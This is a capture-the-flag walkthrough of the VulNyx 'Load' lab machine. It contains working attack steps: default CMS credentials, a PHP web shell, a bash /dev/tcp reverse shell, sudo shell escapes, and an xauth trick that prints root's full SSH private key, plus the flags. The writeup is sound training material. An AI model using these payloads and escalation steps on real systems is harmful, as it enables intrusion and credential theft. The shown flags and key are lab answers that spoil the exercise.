---
title: "VulNyx | Load Walkthrough"
date: 2026-12-20T18:58:48+05:30
description: "VulNyx Load writeup covering RiteCMS default credentials, PHP web shell upload, sudo-based command execution, and root SSH key disclosure."
summary: "Compromised RiteCMS using default administrator credentials and an unrestricted PHP shell upload, escalated from www-data to travis through sudo-enabled crash, then abused xauth to disclose root's SSH private key and gain root access."
platform: "vulnyx"
difficulty: "medium"
os: "Linux"
status: "active"
featured: true
featured_image: "/images/writeups/vulnyx/Load.png"
tags: ["linux", "nmap", "web-enumeration", "ritecms", "default-credentials", "file-upload", "php-web-shell", "remote-code-execution", "reverse-shell", "www-data", "sudo", "crash", "shell-escape", "travis", "xauth", "ssh-private-key", "credential-disclosure", "privilege-escalation", "root"]
skills: ["Nmap", "Gobuster", "CMS enumeration", "Default credential discovery", "File upload exploitation", "PHP web shell", "Remote command execution", "Reverse shell", "Linux user enumeration", "Sudo privilege enumeration", "Interactive utility abuse", "SSH private key extraction", "SSH authentication", "Linux privilege escalation"]
comments: false
draft: false
---

## Overview

<img width="842" height="438" alt="Load" src="/images/writeups/vulnyx/Load.png" />

Load is a Linux machine on VulNyx featuring weak CMS authentication, unrestricted file uploads, and multiple sudo misconfigurations. Initial access is obtained through the RiteCMS 3.0 administration panel using default credentials, allowing a PHP web shell to be uploaded and executed as `www-data`. The `crash` utility can then be executed as `travis` through passwordless sudo, and its shell escape provides access to that account. Finally, a sudo permission on `xauth` is abused to disclose root's SSH private key, enabling SSH access as root.

## Key Vulnerabilities

- RiteCMS 3.0 administration panel protected by weak default credentials.
- File Manager allows uploading a PHP web shell, resulting in remote command execution as `www-data`.
- `www-data` can run `/usr/bin/crash` as `travis` without a password.
- The `crash` utility supports command execution through an interactive shell escape.
- User `travis` can run `/usr/bin/xauth` as root without a password.
- Abuse of `xauth source` exposes the contents of root's SSH private key, allowing SSH access as root.

## 🔎 Enumeration

### Port Scanning

First, scan the target to identify open ports and running services.

```bash
nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.197
```

**Nmap Results:**

```text
$ nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.197
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-19 07:20 -0800
Nmap scan report for 192.168.29.197
Host is up (0.29s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey: 
|   256 a9:a8:52:f3:cd:ec:0d:5b:5f:f3:af:5b:3c:db:76:b6 (ECDSA)
|_  256 73:f5:8e:44:0c:b9:0a:e0:e7:31:0c:04:ac:7e:ff:fd (ED25519)
80/tcp open  http    Apache httpd 2.4.57 ((Debian))
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.57 (Debian)
| http-robots.txt: 1 disallowed entry 
|_/ritedev/
MAC Address: 08:00:27:7C:1E:1C (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 17.91 seconds
```

| Port | Service | Version / Details |
|:---|:---|:---|
| 22 | SSH | OpenSSH 9.2p1 Debian |
| 80 | HTTP | Apache 2.4.57 Debian |

The scan also identifies an interesting entry in `robots.txt`:

```text
/ritedev/
```

### Web Enumeration

Open the web server in a browser:

```text
http://192.168.29.197/
```

<img width="1918" height="938" alt="Screenshot_2026-12-19_07_23_01" src="https://github.com/user-attachments/assets/f8a1c7bc-cddd-44b3-a075-b2de29f14850" />

The homepage displays the default Apache2 Debian page.

Next, enumerate common directories and files using Gobuster.

```bash
gobuster dir -u http://192.168.29.197/ \
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
```

**Interesting results:**

```text
$ gobuster dir -u http://192.168.29.197/ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.29.197/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.htaccess            (Status: 403) [Size: 279]
.hta                 (Status: 403) [Size: 279]
.htpasswd            (Status: 403) [Size: 279]
index.html           (Status: 200) [Size: 10701]
robots.txt           (Status: 200) [Size: 34]
server-status        (Status: 403) [Size: 279]
Progress: 4751 / 4751 (100.00%)
===============================================================
Finished
===============================================================
```

Since the Nmap scan revealed `/ritedev/`, navigate to:

```text
http://192.168.29.197/ritedev/
```

<img width="1918" height="938" alt="Screenshot_2026-12-19_07_29_29" src="https://github.com/user-attachments/assets/ea7c4910-798d-48d4-99a8-be27dcc9715d" />

The page reveals a CMS named `RiteCMS`, with its version displayed at the bottom: `RiteCMS version v3.0`.

### RiteCMS Directory Enumeration

Run Gobuster against the CMS directory.

```bash
gobuster dir -u http://192.168.29.197/ritedev/ \
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
```

**Interesting results:**

```text
$ gobuster dir -u http://192.168.29.197/ritedev/ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt  
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.29.197/ritedev/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.hta                 (Status: 403) [Size: 279]
.htaccess            (Status: 403) [Size: 279]
.htpasswd            (Status: 403) [Size: 279]
admin.php            (Status: 200) [Size: 1108]
cms                  (Status: 301) [Size: 322] [--> http://192.168.29.197/ritedev/cms/]
data                 (Status: 301) [Size: 323] [--> http://192.168.29.197/ritedev/data/]
files                (Status: 301) [Size: 324] [--> http://192.168.29.197/ritedev/files/]
media                (Status: 301) [Size: 324] [--> http://192.168.29.197/ritedev/media/]
templates            (Status: 301) [Size: 328] [--> http://192.168.29.197/ritedev/templates/]
Progress: 4751 / 4751 (100.00%)
===============================================================
Finished
===============================================================
```

The `admin.php` file appears to be the CMS administration login page.

## 🔓 Initial Access – RiteCMS Administrator

Navigate to the administration panel:

```text
http://192.168.29.197/ritedev/admin.php
```

<img width="1918" height="938" alt="Screenshot_2026-12-19_07_46_58" src="https://github.com/user-attachments/assets/e8981ff0-3178-4084-ad66-f4775572028b" />

After searching for the default credentials, the following combination was discovered:

| Username | Password |
|:---|:---|
| `admin` | `admin` |

Log in using these credentials.

<img width="1918" height="938" alt="Screenshot_2026-12-19_07_47_06" src="https://github.com/user-attachments/assets/be80f1f1-71d2-40f0-8648-071b1cada6da" />

The administration interface provides several options, including:

- Home
- Admin
- Pages
- New Page

Navigate to `Admin → Files Manager`.

<img width="1918" height="938" alt="Screenshot_2026-12-19_08_02_55" src="https://github.com/user-attachments/assets/69f080b8-ed23-484b-a7c4-7c653844680e" />

### Upload a PHP Web Shell

The Files Manager provides an upload feature that can be used to upload a PHP web shell.

Create a file named `shell.php` containing:

```php
<?php
system($_GET["cmd"]);
?>
```

<img width="1918" height="863" alt="Screenshot_2026-12-19_08_17_09" src="https://github.com/user-attachments/assets/eb6e2102-b44f-4ee0-8632-d0bc4f33ac26" />


Upload the file through the CMS File Manager.

### Verify Command Execution

After uploading the file, access it through the media directory:

```bash
curl "http://192.168.29.197/ritedev/media/shell.php?cmd=id"
```

**Output:**

```text
$ curl http://192.168.29.197/ritedev/media/shell.php?cmd=id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The result confirms that the uploaded PHP shell executes commands as `www-data`.

## 🐚 Reverse Shell – www-data

Start a Netcat listener on port `443`.

```bash
nc -lnvp 443
```

Prepare a Bash reverse-shell payload:

```bash
bash -c "bash -i >& /dev/tcp/192.168.29.56/443 0>&1"
```

URL-encode the payload:

```bash
echo -e 'bash -c "bash -i >& /dev/tcp/192.168.29.56/443 0>&1"' | jq -sRr @uri
```

**Encoded payload:**

```text
bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.29.56%2F443%200%3E%261%22%0A
```

Trigger the reverse shell through the uploaded web shell:

```bash
curl "http://192.168.29.197/ritedev/media/shell.php?cmd=bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.29.56%2F443%200%3E%261%22%0A"
```

**Listener Output:**

```text
$ nc -lnvp 443                                       
listening on [any] 443 ...
connect to [192.168.29.56] from (UNKNOWN) [192.168.29.197] 45698
bash: cannot set terminal process group (471): Inappropriate ioctl for device
bash: no job control in this shell
www-data@load:/var/www/html/ritedev/media$ 
```

We have successfully obtained a reverse shell as `www-data`.

## 🖥️ Reverse Shell TTY Upgrade

The initial reverse shell is not fully interactive. Let's upgrade it to a proper TTY.

Run:

```bash
script /dev/null -c bash
```

Press `Ctrl + Z`.

Then execute:

```bash
stty raw -echo; fg
```

Reset the terminal:

```bash
reset xterm
```

Set the environment variables:

```bash
export TERM=xterm
export BASH=bash
```

Set the terminal dimensions:

```bash
stty cols 160 rows 45
```

We now have a stable interactive shell.

Verify the shell:

```text
www-data@load:/var/www/html/ritedev/media$ id ; whoami ; hostname
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
load
www-data@load:/var/www/html/ritedev/media$
```

## ⬆️ Privilege Escalation – www-data to travis

Enumerate local users:

```bash
cat /etc/passwd | grep bash
```

**Output:**

```text
www-data@load:/var/www$ cat /etc/passwd | grep bash
root:x:0:0:root:/root:/bin/bash
travis:x:1000:1000:travis:/home/travis:/bin/bash
www-data@load:/var/www$ 
```

The machine contains a regular user named `travis`.

### Check Sudo Permissions

Run:

```bash
sudo -l
```

**Output:**

```text
www-data@load:/var/www$ sudo -l
Matching Defaults entries for www-data on load:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User www-data may run the following commands on load:
    (travis) NOPASSWD: /usr/bin/crash
www-data@load:/var/www$ 
```

The `www-data` user can execute `/usr/bin/crash` as `travis` without a password.

The `crash` utility is an interactive tool for analyzing kernel crash dumps and live kernel state. Its command interface supports shell escapes, which can be abused when the utility is executed with elevated privileges.

### Spawn a Shell as travis

Run the permitted command:

```bash
sudo -u travis /usr/bin/crash
```

At the `crash>` prompt, execute a shell escape:

```text
!/bin/bash
```

This launches a shell with the privileges of `travis`.

Verify access:


```text
travis@load:/var/www$ id ; whoami ; hostname
uid=1000(travis) gid=1000(travis) groups=1000(travis)
travis
load
travis@load:/var/www$ 
```

We have successfully escalated from `www-data` to `travis`.

## 👑 Privilege Escalation – travis to Root

Check the sudo permissions available to `travis`.

```bash
sudo -l
```

**Output:**

```text
User travis may run the following commands on load:

(root) NOPASSWD: /usr/bin/xauth
```

The user can execute `/usr/bin/xauth` as root without a password.

### Abuse xauth to Read Root's SSH Private Key

The `xauth` utility supports a `source` command that reads and processes commands from a file.

Since SSH is running on the target, check whether root has a private key at: `/root/.ssh/id_rsa`.

Execute:

```bash
sudo -u root /usr/bin/xauth source /root/.ssh/id_rsa
```

**Output:**

```text
travis@load:~$ sudo -u root /usr/bin/xauth source /root/.ssh/id_rsa
/usr/bin/xauth:  file /root/.Xauthority does not exist
/usr/bin/xauth: /root/.ssh/id_rsa:1:  unknown command "-----BEGIN"
/usr/bin/xauth: /root/.ssh/id_rsa:2:  unknown command "MIIEpAIBAAKCAQEAn1xk2mDBXCTen7d97aY7rEVweRUsVE5Zl4sGPG/yXLAAuodz"
/usr/bin/xauth: /root/.ssh/id_rsa:3:  unknown command "xjGuAqvTRhG4omhxiJeDr9taOePsIaUGI3Q/qBqUsbnuM/86vu/ANM6+Olzt80fc"
/usr/bin/xauth: /root/.ssh/id_rsa:4:  unknown command "Cv1QVKIdFOweMAiXskvQEV7Fw3qha7fFbf/D8L7BCgXrT70/p9jf4FBroC9pFsRy"
/usr/bin/xauth: /root/.ssh/id_rsa:5:  unknown command "6i7CFxcAfji+OeGu5ezhL21uwkTk22vmnBL1hAqn7p2vOmzg57UkP1VAN819oBLS"
/usr/bin/xauth: /root/.ssh/id_rsa:6:  unknown command "YUKsCrgjKsdQsFCef9lyFty8Dxpmfwg5t0MmLhA/uhDjvQD9k9cR95+Ru5mV467B"
/usr/bin/xauth: /root/.ssh/id_rsa:7:  unknown command "kGad73SHXTHWh9gy0iunAMMveUiEf/qWw2qo8QIDAQABAoIBAARD2sclc8ddjT/F"
/usr/bin/xauth: /root/.ssh/id_rsa:8:  unknown command "D2++1TYFHb9/25HeDvPJWr9fV6M3aq2TVnvldHzJ0Hu9ma1vEirPs0yPmFiYSweT"
/usr/bin/xauth: /root/.ssh/id_rsa:9:  unknown command "fRiR0epT28rt6PwnRpE5pXFEXz78obmzIKaCpRW+yPx4XU53zGePM+BjIvPaYluZ"
/usr/bin/xauth: /root/.ssh/id_rsa:10:  unknown command "rYUGJV5aHJyCEAwwSnXZjhRY0qiU0Tt8VWtwoaltImiNoc9yA7cbWOJcmv4g+YHy"
/usr/bin/xauth: /root/.ssh/id_rsa:11:  unknown command "2ce4xb7DAZFf0p7kVLEL2jvaYImUCT12rIo01+q1z9pntW9Y+1JqVIqkGMNITFEf"
/usr/bin/xauth: /root/.ssh/id_rsa:12:  unknown command "th3cea9fuhVxiAMIj9xLd8uG6/qUAU8ITjRZwOorJJwqwkaTWdxJq8D6+1UBEGyC"
/usr/bin/xauth: /root/.ssh/id_rsa:13:  unknown command "sRXtk8kCgYEA9f2uC7+mDRDWdr2rCaL5hY3XiqNp+PINgYwWm5ELriZORrXV6PwZ"
/usr/bin/xauth: /root/.ssh/id_rsa:14:  unknown command "AIuK7vwoNk7+MkGtveK2GwEocIZMipdnTyIBeaGUExBBgIE16IxIQaDw/zi93PVD"
/usr/bin/xauth: /root/.ssh/id_rsa:15:  unknown command "BoJ5uK+N5pCVQ67VFNfyDoiZn2EbA8pWXAKJMIJUnRpb4o5306grfiMCgYEApdhZ"
/usr/bin/xauth: /root/.ssh/id_rsa:16:  unknown command "He5k7xrccGbu20FnjeMqpfzDVeN8n06ycz4H8L0UMeC22Dy6r/6tFhJWuVmxZpa+"
/usr/bin/xauth: /root/.ssh/id_rsa:17:  unknown command "sbPEAqc6q+WjXzFe2YZ4Fhcyj/t7QXEenWrSF6gQJvBN2glWNWkIrvTFjcI5wY/7"
/usr/bin/xauth: /root/.ssh/id_rsa:18:  unknown command "ECoDHdzGprLpziq73Ukimk2TmRYur7mYIU0Qy9sCgYEAqnif6eJph7p4dZdhdW8s"
/usr/bin/xauth: /root/.ssh/id_rsa:19:  unknown command "7oHqslgm82+DLpjPfgWZi5leO6B92lUCWp9Zq96xW1mIzXk4l1QKkVJPHRPk7VKZ"
/usr/bin/xauth: /root/.ssh/id_rsa:20:  unknown command "NHzDevAftspYKl7g5gR5eom3GZfP89VAGr3G7tcyRmtCFcKORkCUrb+6fnoEB69s"
/usr/bin/xauth: /root/.ssh/id_rsa:21:  unknown command "A516R1S6oJkIvkuu/M4ZPfMCgYBk4Ca8rP/Z7FW/TOzmkm7hgBa15fwOpxNrdxvW"
/usr/bin/xauth: /root/.ssh/id_rsa:22:  unknown command "OxnrVacN+6hb+Px5BojTjw4PKb5dLz4IqtaD4qIuYryvr0EJQOCUV0HbEFVVZfAA"
/usr/bin/xauth: /root/.ssh/id_rsa:23:  unknown command "QjROTVydwrcn81vrmtq8SIhNhKFK2kAVAejpZhuy08qhK58fp1eT0bIAgNye6F3f"
/usr/bin/xauth: /root/.ssh/id_rsa:24:  unknown command "i5e21wKBgQDDCQhaWuW5A5xF4N7obHX9HWgdfNLEABfub2Ysu9xLXdW5lhKxfVsZ"
/usr/bin/xauth: /root/.ssh/id_rsa:25:  unknown command "JAavd3wkMRXHLIOQtOiV9z3F2PmbO3h6yR6esFl0tGcnfZYmaiZJN/MLZKpL9WI/"
/usr/bin/xauth: /root/.ssh/id_rsa:26:  unknown command "WuTyDRk99zQu4GNenQiUDmxYCuOuX5kggXaakAN98THXncO38BAAiA=="
/usr/bin/xauth: /root/.ssh/id_rsa:27:  unknown command "-----END"
travis@load:~$
```

The error messages expose the contents of the private key because `xauth` attempts to interpret each line as a command.

### Extract the SSH Private Key

The following pipeline extracts the quoted text from the error messages:

```bash
sudo -u root /usr/bin/xauth source /root/.ssh/id_rsa 2>&1 \
| grep -oP '"\K[^"]+' \
| sed 's/^-----BEGIN$/& RSA PRIVATE KEY-----/;s/^-----END$/& RSA PRIVATE KEY-----/'
```

Save the extracted output locally as:

```text
root_rsa
```

Set the correct permissions:

```bash
chmod 600 root_rsa
```

### SSH as Root

Use the recovered private key to connect to the target:

```bash
ssh -i root_rsa root@192.168.29.197
```

Verify root access:


```text
u$ ssh -i root_rsa root@192.168.29.197      
The authenticity of host '192.168.29.197 (192.168.29.197)' can't be established.
ED25519 key fingerprint is: SHA256:4K6G5c0oerBJXgd6BnT2Q3J+i/dOR4+6rQZf20TIk/U
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '192.168.29.197' (ED25519) to the list of known hosts.
root@load:~# id ;whoami ;hostname
uid=0(root) gid=0(root) grupos=0(root)
root
load
root@load:~# 
```

We have successfully obtained root access through SSH.



## 🏁 Retrieving the Flags

### User Flag

```bash
cat /home/travis/user.txt
```

```text
root@load:~# cat /home/travis/user.txt 
c08d9e59eb1252c60bf2ec2fd73c87f1
```


### Root Flag

```bash
cat /root/.roooooooooooooooooooooooooooooooooooot.txt
```

```text
root@load:~# cat .roooooooooooooooooooooooooooooooooooot.txt 
85ed9306438d8302cbb4dcbc7c5491b3
```

---

## 🚀 Key Takeaways

- Default CMS credentials can provide unauthorized administrative access.
- An unrestricted file upload that accepts executable PHP files can lead to server compromise.
- Sudo permissions on interactive utilities can create unexpected privilege escalation paths.
- `xauth` can be abused when root execution is allowed and its `source` feature is used to process a sensitive file.
- Exposing root's SSH private key can provide persistent remote access.
- Always audit CMS credentials, upload restrictions, sudo rules, and sensitive file permissions.


---
**Learn → Break → Defend → Repeat**

